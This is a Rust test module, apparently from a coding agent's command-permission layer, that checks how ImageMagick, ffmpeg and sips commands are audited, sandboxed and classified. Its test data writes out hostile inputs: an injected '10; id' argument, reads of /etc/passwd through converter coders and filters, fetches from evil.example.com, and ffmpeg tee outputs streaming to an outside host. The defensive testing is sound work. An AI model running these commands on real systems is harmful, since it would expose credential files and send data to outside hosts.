            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-dump_attachment:t", "x", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-map", "0:v", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-f", "segment", "file:b%d.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-metadata", "x=y", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "file:b.jpg", "file:c.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "http://evil/x"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-t", "10; id", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-frames:v", "99999", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:../a.png", "file:b.jpg"],
        ] {
            assert!(audit_argv(MediaEngine::Ffmpeg, &v(&bad)).is_err(), "ffmpeg {bad:?}");
        }
        assert!(audit_argv(MediaEngine::Sips, &v(&["-s", "format", "jpeg", "a.png", "--out", "b.jpg"])).is_ok());
        for bad in [
            vec!["-s", "format", "ico", "a.png", "--out", "b.ico"],
            vec!["-s", "format", "jpeg", "a.png"],
            vec!["-s", "format", "jpeg", "a.png", "--out", "/tmp/b.jpg"],
            vec!["-s", "format", "jpeg", "-x", "a.png", "--out", "b.jpg"],
            vec!["-s", "profile", "x", "a.png", "--out", "b.jpg"],
            vec!["--resampleWidth", "abc", "-s", "format", "jpeg", "a.png", "--out", "b.jpg"],
            vec!["-s", "format", "jpeg", "a.png", "c.png", "--out", "b.jpg"],
            vec!["-s", "format", "jpeg", "a.png", "--out", "b.jpg", "--extractProfile", "x"],
            vec!["-s", "format", "jpeg", "a.png", "--out", "b.jpg", "--setProperty", "x", "y"],
        ] {
            assert!(audit_argv(MediaEngine::Sips, &v(&bad)).is_err(), "sips {bad:?}");
        }
    }

    #[test]
    fn magick_policy_disables_the_dangerous_coders() {
        let x = magick_policy_xml();
        for c in ["MSL", "MVG", "EPHEMERAL", "URL", "HTTPS", "HTTP", "FTP", "TEXT", "LABEL", "SHOW", "WIN", "X", "CLIPBOARD", "PS", "EPS", "PS2", "PS3", "XPS", "PDF"] {
            assert!(x.split(&['{', '}', ','][..]).any(|t| t == c), "coder {c} missing");
        }
        assert!(x.contains(r#"domain="path" rights="none" pattern="@*""#));
        assert!(x.contains(r#"domain="delegate" rights="none" pattern="*""#));
        for r in ["memory", "map", "disk", "time", "width", "height"] {
            assert!(x.contains(&format!(r#"name="{r}""#)), "{r}");
        }
        assert_eq!(x.matches("<policy ").count(), x.matches("/>").count());
        assert!(x.starts_with("<?xml") && x.trim_end().ends_with("</policymap>"));
        // written once, left alone while unchanged
        let d = tempfile::tempdir().unwrap();
        let p = write_magick_policy(&d.path().join("policy-dir")).unwrap();
        assert_eq!(std::fs::read_to_string(&p).unwrap(), x);
        std::fs::write(&p, "tampered").unwrap();
        write_magick_policy(p.parent().unwrap()).unwrap();
        assert_eq!(std::fs::read_to_string(&p).unwrap(), x, "a tampered policy is restored");
    }

    #[test]
    fn exec_request_is_sandboxed_offline_and_timed() {
        let wd = PathBuf::from("/private/tmp/some-work");
        let cmds = plan(PNG, &ci("a.png", "b.jpg"), &all()).unwrap();
        let dirs = RunDirs { magick_policy_dir: "/data/media/magick-policy".into(), tmp_dir: "/data/media/tmp".into() };
        assert!(cmds[0].exec_request(&wd, None).is_err(), "ImageMagick must not run without its policy directory");
        let r = cmds[0].exec_request(&wd, Some(&dirs)).unwrap();
        assert!(r.sandboxed && !r.allow_network && r.workdir == wd && r.cwd == wd && r.timeout == Duration::from_secs(60));
        let env: std::collections::HashMap<_, _> = r.env.iter().cloned().collect();
        assert_eq!(env["MAGICK_CONFIGURE_PATH"], "/data/media/magick-policy");
        assert_eq!(env["MAGICK_TEMPORARY_PATH"], "/data/media/tmp");
        assert!(r.command.starts_with("'/opt/homebrew/bin/magick' '-limit'"), "{}", r.command);
        let ff = plan(PNG, &ci("a.png", "b.jpg"), &tools(&[MediaEngine::Ffmpeg])).unwrap();
        let r = ff[0].exec_request(&wd, None).unwrap();
        assert!(r.env.is_empty() && !r.allow_network);
        assert!(ff[0].display().starts_with("ffmpeg -hide_banner"));
    }

    // ── what an agent runs through bash ─────────────────────────────────────

    fn class_of(cmd: &str) -> Class {
        let c = crate::parse::parse(cmd);
        classify_media_command(&c[0]).expect("a media command")
    }

    #[test]
    fn converters_started_through_bash_are_denied_the_dangerous_forms() {
        for deny in [
            "magick msl:evil.msl out.png",
            "magick convert url:http://evil.example.com/x.png out.png",
            "convert ephemeral:/etc/passwd out.png",
            "magick 'label:@/etc/passwd' out.png",
            "magick @list.txt out.png",
            "magick x.png -script y.msl",
            "mogrify -delegate x a.png",
            "magick https://evil.example.com/a.png b.png",
            "magick pdf:x.pdf b.png",
            "ffmpeg -i http://evil.example.com/a.mp4 out.mp4",
            "ffmpeg -i concat:a.mp4|b.mp4 out.mp4",
            "ffmpeg -f concat -safe 0 -i list.txt out.mp4",
            "ffmpeg -i x.mp4 -vf movie=/etc/passwd out.mp4",
            "ffmpeg -i pipe:0 out.mp4",
            "ffmpeg -protocol_whitelist file,http -i x.mp4 out.mp4",
            "ffprobe rtmp://evil.example.com/x",
        ] {
            assert!(matches!(class_of(deny), Class::Deny(_)), "{deny}: {:?}", class_of(deny));
        }
        for ask in [
            "magick in.png out.jpg",
            "magick in.png -resize 50% out.png",
            "convert a.png b.jpg",
            "identify a.png",
            "ffplay in.wav",
            "ffmpeg -f avfoundation -i 1 out.mov",
            "ffmpeg -i in.wav -f audiotoolbox -",
            "ffmpeg -i in.mp4 -f tee 'a.mp4|[f=mpegts]udp://evil.example.com:1'",
            "ffmpeg -i in.mp4 -f 'tee' '[f=mpegts]tcp:h:1|b.mp4'",
            "ffmpeg -i in.mp4 -f mpegts srtp:h:1",
            "ffmpeg -f \"$F\" -i 0 a.mov",
            "ffmpeg -f AVFoundation -i 0 a.mov",
            "sips -j evil.js",
            "sips --js evil.js a.png",
        ] {
            assert!(matches!(class_of(ask), Class::Ask(_)), "{ask}: {:?}", class_of(ask));
        }
        // Read-only mode asks about them all, as it did before they were known: `ffprobe -report` writes a file.
        for dev in ["ffprobe -v error -show_streams a.mp4", "afinfo a.wav", "sips -g pixelWidth a.png", "ffmpeg -i in.wav out.mp3", "ffmpeg -i x.mp4 -vf scale=100:-2 y.mp4", "sips -Z 100 a.png --out b.png", "djpeg -outfile a.ppm a.jpg", "afconvert -f WAVE a.m4a b.wav"] {
            assert_eq!(class_of(dev), Class::Dev, "{dev}");
        }
        assert!(classify_media_command(&crate::parse::parse("ls -la")[0]).is_none());
    }
}
